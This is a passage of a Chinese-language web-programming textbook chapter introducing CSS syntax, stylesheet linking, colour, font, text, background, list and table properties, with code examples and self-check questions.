<font size="+1" color="red">OUR prices</font>.
</p>
```

![](img/b9238616310716971170a44e5b96fc70_67_0.png)

欢迎光临“油腻乔’s”！
你永远、永远、永远打不过我们的价格

### 示例 3.1 老式格式化（不要这样做！）

b、i、u 和 font 等元素在旧版 HTML 中是合法的。但在 HTML5 中，它们不鼓励使用或已被弃用，因为它们描述的是外观和格式，而不是内容。

> 弃用
> 官方标记为过时且不鼓励使用。

层叠样式表（“CSS”）描述了网页上信息的外观、布局和呈现方式（与描述页面内容的 HTML 相反）。样式表描述了信息应如何显示，而不是显示什么内容。

可以通过三种方式将样式表信息添加到网页中：使用 style 属性将其内联到单个 HTML 元素中，将其作为 style 元素嵌入到页面的 head 部分中，或者将其放入外部 css 文件中并使用 link 元素将其应用到页面。我们将采用第三种方法，将 CSS 信息放入其自己的文件中。

将 CSS 内容放入其自己的文件中有几个优点。首先，这样 CSS 内容与 HTML 完全分离，强调了内容与呈现的分离。此外，如果样式表是单独的文件，则可以被许多 HTML 文档使用。

### 3.1.1 历史

最初，关于网页的样式信息嵌入在 HTML 内容本身中，但 Web 开发人员看到了内容与呈现分离的必要性。在 1994-96 年，W3C 审查了九种不同的样式表语言提案。在这九种提案中，名为“层叠 HTML 样式表”（当时称为 CHSS）的语言提案胜出，因为它能够具有可继承或“层叠”的样式，并且能够将同一样式表应用于许多页面，并允许多个样式表应用于同一页面。该名称后来缩短为 CSS，因为它可以应用于 HTML 页面以外的文档。

CSS 的第一个官方规范称为 CSS1，由 W3C 于 1996 年底发布。CSS1 包含了大部分核心样式功能，例如边框、外边距、对齐方式、字体和颜色。第二个修订版 CSS2 创建于 1998 年。CSS2 增加了元素的更精细绝对/固定定位、国际化、三维索引和其他功能。2004 年，开始着手修订版 CSS2，称为 CSS 2.1，在过去十年中一直是大多数 Web 浏览器支持的 CSS 官方版本。尽管 CSS 2.1 已存在多年，但其规范和功能一直由 W3C 不断调整和完善；CSS 2.1 规范的最后正式版本于 2011 年 7 月发布。大多数当前 Web 浏览器通常支持 CSS 2.1 的绝大多数属性和功能，只有少数例外。

随着 HTML5 的发展，W3C 正在开发第三个版本的 CSS，称为 CSS3。CSS3 包含大量新功能，例如文本旋转和缩放、透明度、圆角边框、动画、颜色渐变、多列布局等。

在撰写本文时，并非所有 Web 浏览器都能正确支持 CSS3 的每个新功能。因此，在整本教材中，当我们展示 CSS3 中的新 CSS 属性或功能时，我们会在该属性旁放置官方 CSS3“盾牌”徽标：[image]。这样您就会知道，该属性可能无法在旧版浏览器的用户端正常工作。每个 Web 开发人员都必须在使用最新功能和触达最广泛受众之间做出艰难的抉择。

### 3.1.2 CSS 语法

CSS 文件包含一条或多条规则。规则是 CSS 的基本单元，用于指定一组页面元素或标签，以及要应用于它们的一组样式。

> 规则
> 描述一组页面标签和要应用于这些标签的一组样式的 CSS 语句。

每条规则由一个或多个选择器组成，用于描述样式应用于哪些内容。在选择器之后，规则列出了应应用于所选内容的呈现属性及其值。CSS 规则的语法如示例 3.2 所示。

```
selector {
property: value;
...
property: value;
}
```

### 示例 3.2 CSS 选择器语法模板

示例 3.3 中的 CSS 规则将页面中的所有段落设置为使用红色 Trebuchet MS 字体编写。（在我们的 CSS 示例中，假设显示的 CSS 代码是已链接到 HTML 文档的 .css 样式表文件的一部分）。

```
<p>20% off, this weekend only!</p>
```

```
p {
font-family: "Trebuchet MS";
color: red;
}
```

本周末仅 20% 折扣！

### 示例 3.3 HTML 代码和 CSS 规则

属性名称始终为小写。多单词名称的属性使用连字符分隔，例如 font-family 或 list-style-type。CSS 规则包含多个选择器是合法的，如示例 3.4 中的语法模板所示。

```
selector1, selector2, ..., selectorN {
property: value;
...
property: value;
}
```

### 示例 3.4 带有多个选择器的 CSS 规则语法模板

例如，示例 3.5 中的规则将一级标题和二级标题都设为绿色。

```
h1, h2 {
color: green;
}
```

### 示例 3.5 带有多个选择器的 CSS 规则

### 3.1.3 将 CSS 应用于网页

| 元素 | link |
| :--- | :--- |
| 描述 | 链接到外部文件，例如样式表 |
| 语法 | `<link href="filename" type="text/css" rel="stylesheet" />` |

将样式应用到网页中最清晰、最便携的方式是使用外部样式表。这是通过在 HTML 文件的 head 部分中包含 link 元素来完成的。示例 3.6 显示了如何将名为 style.css 的 CSS 文件中的样式应用到页面：

```
<link href="style.css" type="text/css" rel="stylesheet" />
```

### 示例 3.6 链接到外部样式表

从技术上讲，在 HTML5 中 type 属性是可选的，可以从 rel 推断出来，但在旧版浏览器中它是必需的，因此我们将包含它以确保我们的页面尽可能兼容。

样式信息也可以通过将 style 元素放在页面的 header 中来嵌入 HTML 文件，如示例 3.7 所示，尽管我们认为这是不良做法。

```
<!DOCTYPE html>
<html>
<head>
<title>Chapter 1</title>
<style type="text/css">
h1 {
color: red;
}
</style>
</head>
<body>
<h1>This heading will be red now.</h1>
</body>
</html>
```

### 示例 3.7 嵌入式样式（避免！！）

最后，可以使用 style 属性将样式信息内联到页面上的特定元素。内联样式具有最高优先级，并会覆盖应用于该元素的任何其他样式。应用内联样式时，不指定选择器，因为样式规则隐式地应用于它们附加到的元素。

```
<h1 style="color: blue;">
This heading will be blue now.
</h1>
```

### 示例 3.8 内联样式（避免！！）

可以将多个样式表链接到同一页面。每个 CSS 文件中的所有样式都将被应用。如果两个样式表使用相同的选择器定义了冲突的样式，则将使用后者的属性。





## 样式建议

Don't mix CSS and HTML.

![](img/b9238616310716971170a44e5b96fc70_71_0.png)

虽然你可以将样式内联并将其嵌入到网页中，但精英 Web 开发者尽可能避免以这些方式应用样式。内联样式模糊了内容与表现之间的分离。它们无法在多个网页之间共享。它们还会用 CSS 信息杂乱你的 HTML 代码。保持 CSS 分离将使你的页面保持整洁、更易于阅读，并且在概念上更纯粹。在编写 HTML 时，请专注于内容以及表示内容的适当标签，而不是其外观或样式。

将样式表链接到页面时，可以指定一个可选的 media 属性，用于控制何时应用样式表。例如，你可以仅针对移动设备（如手机和平板电脑）应用样式表，或仅在屏幕上应用（但在从打印机打印页面时不应用），等等。如果你希望在页面在不同屏幕尺寸、字体等的设备上查看时指定不同的样式和布局，这将很有用。表 3.1 列出了 media 属性的所有可能值。

```
<link href="style.css" type="text/css" rel="stylesheet" media="screen" />
```

示例 3.9 带有 media 属性的样式表

| 所有 | 听觉 | 盲文 | 掌上设备 | 打印 |
| --- | --- | --- | --- | --- |
| 投影 | 电传 | 电视 | 屏幕 | |

表 3.1 media 属性的值

如前所述，我们建议专门使用 link 标签将 HTML 文档连接到外部 CSS 样式表文件。顺便提一下，link 标签还可用于链接到其他类型的资源，例如为网页设置收藏夹图标或 favicon。页面的 favicon 是一张小图片，在浏览器中显示或作为书签时会显示出来。设置 favicon 的一般语法如示例 3.10 所示。

```
<link href="filename" type="MIME type" rel="shortcut icon" />
```

示例 3.10 收藏夹图标（"favicon"）语法模板

例如，如果你有一个存储在与网页同一目录下的文件 yahoo.gif 中的红色 "Y" 图标图片，你可以使用示例 3.11 所示的代码将其作为页面的 favicon。

```
<link href="yahoo.gif" type="image/gif" rel="shortcut icon" />
```

![](img/b9238616310716971170a44e5b96fc70_71_1.png)

示例 3.11 Favicon

在接下来的章节中，我们将介绍 CSS 属性，这些属性将允许你使用不同的颜色、字体和其他文本装饰来设计网页的内容。

## 3.1.4 颜色属性

| CSS 属性 | 描述 | 值 |
|---|---|---|
| color | 前景（文本）颜色 | 一种颜色（按名称、RGB 或十六进制指定） |
| background-color | 元素的背景颜色 | 一种颜色（按名称、RGB 或十六进制指定） |

表 3.2 颜色属性

CSS 使用 color 属性为 HTML 元素指定前景颜色。当指定前景颜色时，会设置内容文本和边框的颜色。要设置内容的背景颜色，请使用 background-color 属性。示例 3.12 显示了可以放入 HTML 文档并链接到该文档的 CSS 样式表中的代码。

```
<p>Whoa. I know kung fu.</p>
p {
 color: green;
 background-color: yellow;
}
```

哇。我会功夫。

示例 3.12 颜色样式

颜色可以通过多种方式指定：

- 预定义的颜色名称，例如 orange
- 红绿蓝颜色代码，例如 rgb(255, 165, 0)
- 半透明红绿蓝-alpha 颜色代码，例如 rgba(255, 165, 0, 0.5)
- 色相-饱和度-亮度（-alpha）颜色代码，例如 hsl(128, 128, 64)
- 十六进制颜色代码，例如 #ffa500

表 3.3 列出了所有现代浏览器都认识的标准颜色名称。某些浏览器认识的颜色比这些更多，但表中的颜色保证在所有浏览器中都能工作。

| 青色 | 黑色 | 蓝色 | 紫红色 |
|---|---|---|---|
| 灰色 | 绿色 | 亮绿色 | 栗色 |
| 军蓝 | 橄榄色 | 紫色 | 红色 |
| 银色 | 蓝绿色 | 白色 | 黄色 |

表 3.3 颜色名称

说到颜色，保持简单。许多经验不足的 Web 开发者希望他们的网站看起来独特，因此他们选择了离奇的配色方案。通常这只会让页面难以阅读。大多数标准文本在白色背景上使用黑色效果最好。如果你使用其他颜色，请确保它们有足够的对比度以便阅读。无论你多么喜欢《黑客帝国》，黑色背景上的彩色文本通常看起来很糟糕。除非页面确实需要，否则避免使用黑色背景。

> **别当菜鸟**
> 避免使用难看的配色方案

如你所知，计算机使用红色、绿色和蓝色作为其原色。CSS 允许你使用红绿蓝（"RGB"）颜色代码来指定颜色，该代码包含三个值，分别指定这三种颜色中 0（无）到 255（全用）的用量。全 0 表示黑色，全 255 表示白色。示例 3.13 指定将所有 h2 和 h3 元素绘制为半红、无绿、全蓝，从而产生深紫色：

```
h2, h3 {
    color: rgb(128, 0, 255);
}
```

### 示例 3.13 RGB 颜色

你也可以使用十六进制（"hex"）代码以十六进制格式指定红、绿、蓝值。在十六进制数中，每个数字可以是 0-9 或 A-F 中的 16 个可能值之一（分别代表 10-15）。左边的每个数字的值是右边数字的 16 倍。例如，考虑十六进制数 B7。B 在十六进制中是 11，且 B 位于 16 的位上，因此 B7 表示十进制数 (16 * 11 + 7) 或 183。使用两个十六进制数字，你可以表示 00 到 FF 的数字，换句话说，是 0 到 (16 * 15 + 15) = 255 的数字。

CSS 十六进制颜色代码包含一个 # 符号，后跟六个十六进制数字。前两个数字表示 0 到 255 的红色值，接下来两个数字表示 0 到 255 的绿色值，最后两个数字表示 0 到 255 的蓝色值。示例 3.14 所示的样式表示与示例 3.13 所示相同的深紫色。

```
h2, h3 {
    color: #8000FF;
}
```

### 示例 3.14 十六进制颜色

以这种方式表示颜色可能看起来很奇怪。十六进制格式的一个好处是其紧凑性：你可以用恰好六个十六进制数字表示任何颜色。但是，如果你使用的是 CSS 中有名称的颜色（例如 red 或 orange），我们仍建议使用名称，而不是等效的十六进制代码（例如 #FF0000 或 #FFAA00）。

## 你知道吗：关键词堆砌，白底白字

搜索引擎会抓取网页，这意味着它们会下载页面，在文本中查找关键词和链接，然后抓取这些链接指向的页面。搜索引擎使用页面上的单词来决定在后续搜索中显示哪些结果以及以什么顺序显示。

网页发布者知道，如果他们在页面中增加关键词（例如 "cheap home loans"）的副本数量，他们的页面在搜索引擎中可以获得更好的排名。这种做法称为 *关键词堆砌*。例如：

cheap cheap cheap cheap cheap home loans home loans home loans home loans

（我只能想象上面的内容会对我们书籍的搜索排名造成什么影响！）

关键词堆砌的问题在于，虽然它能欺骗搜索引擎，但无法欺骗用户，用户会将所有这些多余的单词视为垃圾或缺乏专业性的标志。因此，恶意页面作者会在白色背景上使用白色文本。搜索引擎可以正常看到文本，但你不会。

幸运的是，搜索引擎已经变得更聪明了，关键词堆砌在很大程度上已不再能欺骗它们。但这种做法在 Web 的一些不那么体面的角落中仍然存在。

## 3.1.5 CSS 注释

### 关键词堆砌

将许多单词副本插入网页，试图提高其搜索引擎排名。

像这本教科书中的所有语言一样，CSS 允许注释。如你所料，CSS 中的注释会被浏览器忽略。使用它们进行文档编写，或将样式或属性“注释掉”。

CSS 使用 C 风格的 `/*` 和 `*/` 来包围注释，注释可以跨越一行或多行。不要将其与 HTML 的注释语法 `<!--` 和 `-->` 混淆。一个快速的记忆法：CSS 对其内容使用“C 风格语法”。示例 3.15 展示了 CSS 注释的示例。

```
/* The following is patterned after
cnn.com's design. */
p {
 font-weight: bold;
 font-style: italic;
 /* font-size: 200%; */
}
```

### 示例 3.15 CSS 注释

大多数 Web 开发者不会对其代码进行太多注释。部分原因是 HTML 和 CSS 比许多其他计算机语言更具声明性且更具自我解释性。过多的注释实际上会使你的页面可读性降低。我们建议在 .css 文件顶部以及任何值得进一步解释的样式上添加注释标题，例如我们将在下一章中看到的复杂布局样式。你的讲师或工作场所可能有自己的注释政策。





## 自我检查

- 1. CSS 语言的目的是什么？为什么不直接将此功能包含在 HTML 本身中，而要创建一种单独的语言？
- 2. 为什么使用 link 标签将 CSS 代码放在外部文件中是一种良好做法，而不是直接将其放在页面的 HTML 内？
- 3. 写出将 CSS 文件 mystyles.css 附加到页面所需的 HTML 代码行。
- 4. 在 CSS 中指定颜色的三种方式是什么？假设你想要棕色背景。你将如何指定棕色颜色？（你可能需要查阅参考部分给出的 HTML 颜色表链接之一。）
- 5. 指出以下 CSS 代码中的三个错误：

```
<!-- my CSS file, by Steve Student -->
p {
color = red;
background = green;
}
```

## 3.2 CSS 属性

在本节中，我们将介绍许多最常用的 CSS 属性。这些属性根据它们修改的外观方面或应用的标签类型，分为多个类别。

### 3.2.1 字体属性

| CSS 属性 | 描述 | 值 |
| :--- | :--- | :--- |
| font-family | 要使用的字体名称 | 例如 serif 或 "Courier New" 这样的名称 |
| font-size | 要显示的文本大小 | 单位值、百分比或命名值 |
| font-style | 是否斜体 | normal（默认）、italic、oblique |
| font-weight | 是否加粗 | normal（默认）、bold、bolder、... |
| font-variant | 将小写显示为大写 | normal（默认）、small-caps |
| font | 设置所有字体属性 | style weight size family |

你可能知道，字体是一组可用于设置屏幕上文本外观的文本字符形状。有许多属性可用于为文本内容设置字体样式。我们不会介绍所有字体属性，但如果你想了解更多关于如何设置字体样式的信息，W3 Schools 提供了字体属性的完整列表。

### 字体系列（名称）

font-family 属性指定用于呈现给定 HTML 元素文本的字体。

示例 3.16 演示了为各种元素设置字体。

```
h2 {
font-family: "Arial Narrow";
}
p {
font-family: "Georgia";
}
```

我是二级标题。

我是一个段落。

### 示例 3.16 设置字体

多字体名称必须用引号括起来，例如 "Times New Roman"。虽然不必要，但我们也会为单字体名称加引号以保持一致性，例如 "Arial"。

衬线是字母边缘上的小突出部分。有些字体（如 Times New Roman）在字母上放置衬线以产生视觉效果。不使用衬线的字体通常称为无衬线字体（“sans”在法语中意为“没有”）。大多数书籍使用衬线字体，并且通常认为衬线字体在印刷页面上比无衬线字体更易读。但衬线在计算机屏幕上有时难以阅读，因此许多网站主要使用无衬线字体以获得更简洁的外观。

等宽字体是指每个字母在屏幕上占据完全相同宽度的字体。Courier 是等宽字体的常见示例。相比之下，Times New Roman 或 Arial 等可变宽度字体会将某些字母（如“i”）绘制得比其他字母（如“m”）更细。可变宽度字体通常被认为比固定宽度字体更悦目、更易读，但在某些特殊情况下除外，例如显示程序源代码时。

| serif | sans-serif | variable width | monospace |
|---|---|---|---|
| a | a | hello | hello |

### 表 3.5 字体差异

一个问题是字体在不同操作系统和计算机之间有所不同。你永远无法确定访问你页面的用户安装了哪些字体。因此，建议在 CSS 中列出多个字体系列。你可以通过用逗号分隔它们来实现这一点。当浏览器遇到规则时，它会按顺序检查每个字体，并使用系统上可用的第一个字体。

CSS 还识别一组通用字体名称，如表 3.6 所示。通用字体不按名称指特定字体，而是指字体的一般类别，例如 cursive 或 monospace。每个浏览器和操作系统都保证在该类别中拥有一种字体。

| cursive | fantasy | monospace | sans-serif | serif |
|---|---|---|---|---|

### 表 3.6 通用字体系列

如果你想确保无论用户安装了哪些字体，你的页面都会大致按照你的意图显示，你应该在 CSS 规则中列出任何特定字体之后的通用字体，如示例 3.17 所示。

```
p {
    font-family: "Garamond", "Times New Roman", serif;
}
```

### 示例 3.17 多种和通用字体

font-family 值的理想设置是按以下顺序排列的字体列表：

- * 你真正想要的字体
- * 通常在主要操作系统上安装的另一个或两个类似字体
- * 最近的通用系列名称

示例 3.18 中的样式无论谁访问页面，看起来都应该非常相似。

```
p {
    font-family: "Helvetica", "Verdana", "Arial", sans-serif;
}
```

### 示例 3.18 精心选择的字体系列列表

你也可以将自己的字体嵌入网页中。我们将在后续部分介绍这一点。

### 字体大小

font-size 属性指定页面上元素文本的大小。示例 3.19 将所有段落设置为使用 14pt 字体大小。

```
p {
  font-size: 14pt;
}
```

### 示例 3.19 字体大小

字体大小（以及屏幕项目的大小）可以用多种方式指定：

- 像素（px）、点（pt）和 em 尺寸（em）等单位
- 百分比字体大小，例如 120%
- 绝对字体大小，例如 small
- 相对字体大小，例如 larger

像素（px），即“图像元素”的缩写，是计算机显示器上的一个点。点（pt）应该代表屏幕上 1/72 英寸。em 尺寸（em）大约是元素当前字体中字母“n”的大小。1em 代表字体大小的 100%。

> pixel
> 计算机屏幕上的最小点；用于衡量屏幕元素大小的单位。

就相对大小而言，em 比 pt 大得多，而 pt 通常比 px 大一点。图 3.1 比较了几个相似的字体大小。

18px, 18pt, 1.8em

### 图 3.1 字体大小比较

你也可以将字体大小指定为百分比。这相对于该元素的标准字体大小，标准大小被视为 100%。示例 3.20 演示了这一点。

```
h6 {
  font-size: 125%;
}
```

### 示例 3.20 作为百分比的字体大小

有许多预定义的文本值可用于指定字体的绝对大小，例如 small。为了将这些值转换为实际大小，浏览器保留一个预定义表，将每个文本值映射到一个单位大小，例如 small 对应 10pt。

除了命名的绝对字体大小之外，还有两个命名的相对字体大小：smaller 和 larger。这些会将字体大小上下调整到元素父元素最近的命名字体大小级别。例如，如果 body 元素的字体大小设置为 small，并且我们希望 body 内部的 p 元素稍大一些，通过将 p 元素的字体大小设置为 larger，p 元素将按浏览器为 large 定义的大小呈现。

使用命名字体大小的缺点是，每个浏览器可能对应不同的单位值，因此同一页面在不同浏览器中可能看起来不同。但是，如果你想要一种快速粗糙的方法来指定字体大小，表 3.7 显示了预定义命名字体大小值的完整列表。

| xx-small | x-small | small |
| medium | large | x-large |
| xx-large | smaller | larger |

### 表 3.7 字体大小名称

### 字体样式和粗细

font-style 属性用于指定给定元素的文本是否应为斜体。其相关值为 italic 和 normal；大多数元素的默认值为 normal。

font-weight 属性与 font-style 类似，但表示粗细。其相关值为 bold 和 normal；大多数元素的默认值为 normal（尽管某些元素默认为 bold，例如标题 h1 到 h6）。示例 3.21 演示了同时设置这两个属性。

```
p {
  font-weight: bold;
  font-style: italic;
}
```

你想知道真相吗？你承受不了真相！

### 示例 3.21 字体粗细和样式

### font 属性

有一个名为 font 的简写属性，可让你在一步中设置字体的许多方面。要使用 font 属性，请按上面列出的顺序列出各种字体属性对应的值，每个值之间用一个空格分隔。你不需要列出上述所有属性的值，但至少必须包含字体大小和字体系列。如果缺少其他属性，将使用默认值。

```
p {
  font: italic bold 14px "Comic Sans MS", cursive;
}
```

你好...我爱你，
你愿意告诉我你的名字吗？

### 示例 3.22 font 属性




## 字体嵌入

| 规则 | @font-face |
| :--- | :--- |
| 描述 | 将字体嵌入您的网页 |
| 语法 | @font-face { font-family: "name of font"; src: url(your URL) format("format"); } |

CSS3 包含一项用于将字体嵌入网页的新功能，以确保所有用户都能使用您喜欢的任何字体正确查看页面。首先，您必须在网上找到字体文件，或将字体文件与 HTML 和 CSS 文件一起上传到 Web 服务器。（一种字体文件类型示例是 .ttf TrueType 字体文件，如 Windows 上所用。）然后，在您的 CSS 文档中，使用新的 @font-face 规则告诉页面有关您的字体。定义新字体后，您可以在 CSS 文件的其他地方使用您赋予的字体系列名称来引用它。示例 3.23 演示了名为 Kimberley 的嵌入式字体用作默认段落字体。

```
@font-face {
    font-family: "Kimberley";
    src: url(http://www.princexml.com/fonts/larabie/kimberle.ttf)
    format("TrueType");
}

p {
    font-family: "Kimberley", "Helvetica", sans-serif;
    font-size: 1.5em;
}
```

**你好，世界！这是一个段落。**

### 示例 3.23 嵌入式字体

请记住，旧版 Web 浏览器无法理解 @font-face 规则，因此像示例中所示提供回退字体列表仍然是重要的做法。如果用户的浏览器不支持 @font-face 或无法成功加载 kimberle.ttf 文件，它将回退到 Helvetica 或系统上可用的默认 sans-serif 字体。

## 3.2.2 文本属性

| CSS 属性 | 描述 | 值 |
| :--- | :--- | :--- |
| text-align | 内联内容的对齐方式 | left, center, right, justify |
| text-decoration | 下划线等 | underline, overline, line-through, blink, none |
| text-indent | 缩进首行 | 尺寸 (px, pt, %, em) |
| text-overflow | 如何处理过长文本 | clip, ellipsis, ellipsis-word |
| text-shadow | 文本旁的“阴影” | 两个距离 (px, pt, %, em) 加上可选的阴影颜色 |
| text-transform | 修改文本的大小写 | capitalize, uppercase, lowercase |
| line-height | 每行的垂直尺寸 | 尺寸 (px, pt, %, em) |
| letter-spacing | 字母之间的水平间距 | 尺寸 (px, pt, %, em) |
| word-spacing | 单词之间的水平间距 | 尺寸 (px, pt, %, em) |

CSS 还有其他可影响文本外观的属性。示例 3.24 展示了一段设置多个文本属性的代码（虽然不幸的是，印刷教科书无法显示闪烁文本，因此显示的输出中单词 "complete" 为实心）。请注意，第一行缩进 5em，而后续行则没有。

```
<p>
Strike me down with all of your hatred and
<br /> your journey towards the dark side
will be <strong>complete</strong>.
</p>

p {
  text-align: justify;
  text-decoration: underline;
  text-indent: 5em;
}
strong {
  text-decoration: blink;
}
```

用你所有的仇恨击倒我，你通往黑暗面的旅程将会完成。

### 示例 3.24 文本属性

text-decoration 的 none 值可用于移除原本会有装饰的元素上的装饰。最常见的示例是移除链接的下划线。例如，示例 3.25 中的单词 "MySpace" 没有下划线，但它仍然链接到 myspace.com：

```
<p>
OMG, check out my page on
<a href="http://www.myspace.com/">MySpace</a>, bro!
</p>
```

```
a {
text-decoration: none;
}
```

OMG，快来看看我的 MySpace 页面，兄弟！

### 示例 3.25 无装饰链接

示例 3.26 演示了一些用于调整间距和行高的其他文本属性。

```
p {
letter-spacing: 0.25em;
line-height: 1.5em;
word-spacing: 3em;
}
```

用你所有的仇恨击倒我，你通往黑暗面的旅程将会完成。

### 示例 3.26 更多文本属性

在 90 年代末，许多 Web 开发者在网页中加入闪烁文本以强调特定文本。（HTML 甚至有一个现已弃用的 blink 标签，或许是整个语言中最令人羞耻的标签。）互联网用户集体认为闪烁文本既糟糕又令人烦躁。这就像写一封全大写字母的电子邮件：你根本就不应该这么做。W3C 本身也不太喜欢闪烁文本。其 Web 无障碍指南指出：“如果使用闪烁内容……，请提供停止闪烁的机制。”因此，我们建议不要使用闪烁文本，除非您的页面在报告自然灾害。也许即使那样也不应该。

**不要做新手**
避免使用闪烁文本

## 3.2.3 背景属性

| CSS 属性 | 描述 | 值 |
| :--- | :--- | :--- |
| background-color | 用于填充背景的颜色 | 颜色（名称、RGB 或十六进制） |
| background-image | 放置在背景中的图像 | url(图像 URL) |
| background-position | 背景图像的位置 | 用于 x/y 的两个标记，如 top、bottom、left、right、center，或尺寸 (px, pt, %, em) |
| background-size | 背景图像的缩放 | 尺寸 (px, pt, %, em)、cover 或 contain |
| background-repeat | 图像是否应重复 | repeat（默认）、repeat-x、repeat-y 或 no-repeat |
| background-attachment | 图像是否随页面滚动 | scroll（默认）、fixed |
| background | 设置所有值的简写属性 | ... |

有几个 CSS 属性可用于在元素后面设置背景。背景图像是作为 url() 包装中指定的外部图像文件的 URL 给出的。URL 可以是完整的绝对路径，也可以只是一个文件名；如果只是文件名，浏览器将在包含网页和 CSS 数据的同一文件夹中查找。示例 3.27 展示了在整个页面 body 上设置背景的基本示例。

```
body {
  background-image: url(smiley.png);
}
```

![](img/b9238616310716971170a44e5b96fc70_83_0.png)

### 示例 3.27 背景图像

您可以指定其他属性来控制背景图像的显示方式。示例 3.28 展示了一个已重新定位、调整大小且仅水平重复（而非垂直重复）平铺方式的背景图像。

```
body {
  background-image: url(smiley.png);
  background-position: bottom right;
  background-repeat: repeat-x;
  background-size: 25px;
}
```

![](img/b9238616310716971170a44e5b96fc70_83_1.png)

### 示例 3.28 具有其他属性的背景图像

## 3.2.4 列表属性

每种列表类型都有默认外观：无序列表在每个列表项上使用实心圆点项目符号，而有序列表为每个列表项编号。但您可以通过设置列表的 list-style-type CSS 属性来更改列表中编号或项目符号的样式。

| 属性 | list-style-type |
| :--- | :--- |
| 描述 | 列表中项目符号或编号的样式 |
| 值 | none 无标记 |
| | disc (ul 的默认值) 实心圆 |
| | circle, square 空心圆或实心方块 |
| | decimal (ol 的默认值) 1, 2, 3, ... |
| | decimal-leading-zero 01, 02, 03, ... |
| | lower-roman i, ii, iii, iv, v, ... |
| | upper-roman I, II, III, IV, V, ... |
| | lower-alpha a, b, c, d, e, ... |
| | upper-alpha A, B, C, D, E, ... |
| | lower-greek Alpha, Beta, Gamma, ... |
| | hebrew, armenian, georgian, hiragana, katakana, ... |

示例 3.29 演示了使用小写罗马数字的有序列表。列表的缩进量由其左内边距决定，我们将在下一章中讨论。

```
<p>The worst prequel episodes ever:</p>
<ol>
  <li>The Phantom Menace</li>
  <li>Attack of the Clones</li>
  <li>Revenge of the Sith</li>
</ol>
ol {
  list-style-type: lower-roman;
}
```

有史以来最差的前传剧集：

- i 幽灵的威胁
- ii 克隆人的进攻
- iii 西斯的复仇

### 示例 3.29 列表类型样式

## 3.2.5 表格属性

HTML 表格也可以使用 CSS 进行样式设置。在本节中，我们除了使用表格特定的 CSS 属性（例如 `caption-side`）外，还使用 CSS 字体和颜色属性，以及两个新的 HTML 元素 `col` 和 `colgroup`，来更改表格的外观。

| 属性 | caption-side |
| :--- | :--- |
| 描述 | 设置表格标题的位置 |
| 值 | top（默认）、bottom、left、right |

要更改所有表格内容（标题、行和单元格）的外观，可以使用 `table` 选择器添加样式。示例 3.30 使用 `table` 选择器将“Beverage Caffeination”表格中的所有文本样式设置为 14px Comic Sans MS 字体。您也可以使用 CSS 为表格中的特定元素添加样式。默认情况下，标题的 `font-weight` 为 `normal`，但在示例 3.30 中，我们为 `caption` 设置了粗体 `font-weight`。`tr` 选择器为行内的所有元素（包括标题和单元格）设置样式（如示例 3.30 所示，通过使用 `tr` 选择器为行标题文本设置蓝色 `color`）。要设置表格标题和表格单元格的样式，可以使用 `th` 和 `tr` 选择器。在示例 3.30 中，标题被斜体化并加下划线（标题默认具有粗体 `font-weight` 和居中对齐），而常规表格单元格内容具有黄色 `background-color` 并右对齐（表格单元格的默认文本对齐方式为左对齐）。示例 3.30 还使用了 `caption-side` 属性将标题“Beverage Caffeination”移动到表格左侧。

```
table {
  caption-side: left;
  font: 14px "Comic Sans MS";
}

caption {
  font-size: 18px;
  font-weight: bold;
}

tr {
  color: blue;
}

th {
  font-style: italic;
  text-decoration: underline;
}

td {
  background-color: yellow;
  text-align: right;
}
```

![](img/b9238616310716971170a44e5b96fc70_85_0.png)

### 示例 3.30 表格样式




注意示例 3.30 中表格和 caption 选择器之间的 font-size 冲突是如何解决的：最接近内容的样式（即 caption 选择器的字体）决定了 caption 中文本的大小。

使用 tr 选择器为行设置样式很容易，但如果我们想为列设置样式会怎样呢？一种选择是为列创建一个类，并将列中每个 td 和 tr 标签的 class 属性设置为该 CSS 类。此选项受所有浏览器支持。第二种选择是通过 col 和 colgroup 元素。col 标签可用于定义应用于整个列的样式。colgroup 标签将多个 col 标签分组在一起，以一次性为一组列设置样式。使用 col 和 colgroup 标签的最佳方法是为列的样式创建一个 CSS 类，并将这些标签的 class 属性设置为该 CSS 类。样式按 col 和 colgroup 标签在 table 标签中声明的顺序应用于列。示例 3.31 展示了 col 和 colgroup 的用法。

| 元素 | col | colgroup |
|---|---|---|
| 描述 | 列（用于样式） | 列组（用于样式） |
| 语法 | `<col attributes />` | `<colgroup attributes>`<br>`<col attributes />`<br>`...`<br>`<col attributes />`<br>`</colgroup>` |

```html
<table border="1">
<col class="product"/>
<colgroup class="facts">
<col /> <col class="fat" />
</colgroup>
<tr>
<th>Product</th>
<th>Size (oz)</th>
<th>Caffeine (mg)</th>
<th>Fat (g)</th>
</tr>
<tr><td>Green Tea</td><td>8</td><td>20</td><td>0</td></tr>
<tr><td>Dark chocolate</td><td>2</td><td>20</td><td>19</td></tr>
</table>
```

```css
.product {
  text-align: center;
  text-decoration: underline;
}

.facts {
  background-color: pink;
}

.fat {
  font-style: italic;
}
```

| 产品 | 大小 (oz) | 咖啡因 (mg) | 脂肪 (g) |
|---|---|---|---|
| 绿茶 | 8 | 20 | 0 |
| 黑巧克力 | 2 | 20 | 29 |

## 示例 3.31 col 和 colgroup 元素

与在 colgroup 内指定单个 col 标签不同，也可以为组指定 span 属性，指示其适用的列数。例如，如果我们不想将 Fat 列设置为斜体，那么以下也是声明最后一列组的合法方式：

```html
<colgroup class="facts" span="3"></colgroup>
```

## 自我检查

- 6. 将页面设置为使用 text-decoration: blink; 为什么可能不妥？
- 7. 编写必要的 CSS 代码，以将页面中所有段落的字体设置为 Helvetica，大小为 14pt。
- 8. 编写必要的 CSS 代码，以给页面设置 puppies.jpg 的平铺背景图像。
- 9. 以下 CSS 代码有什么问题？至少指出四个语法错误或错误。

```css
p {
  background-color: red;
  foreground-color: yellow;
  Font-Family: Times New Roman, serif;
}

h1, h2, h3, {
  font-style: bold;
  font-size: 24em;
}
```

## 3.3 更多 CSS 语法

现在我们已经学习了 CSS 的入门样式设置，让我们学习更多 CSS 规则和语法，以便为更具体的元素集合设置样式。

### 3.3.1 样式继承和冲突

你应用于元素的大多数样式规则也适用于嵌套在其中的任何元素。这样的 CSS 属性（如字体和颜色）被认为是从外部元素 *继承* 到内部元素的。

> **继承 (CSS)**
> 将元素上的样式规则也应用于其内部元素的过程。

样式继承的一个常见示例是将样式应用于整个页面 body。选择器为 **body** 的样式将应用于页面 **body** 中的所有内容。当然，你可以通过创建特定于这些元素的样式规则，为 body 内部的元素添加其他样式。注意示例 3.32 中的所有文本都带有下划线，这是因为应用于页面 body 的样式规则。

```html
<body>
<h4>Heading</h4>
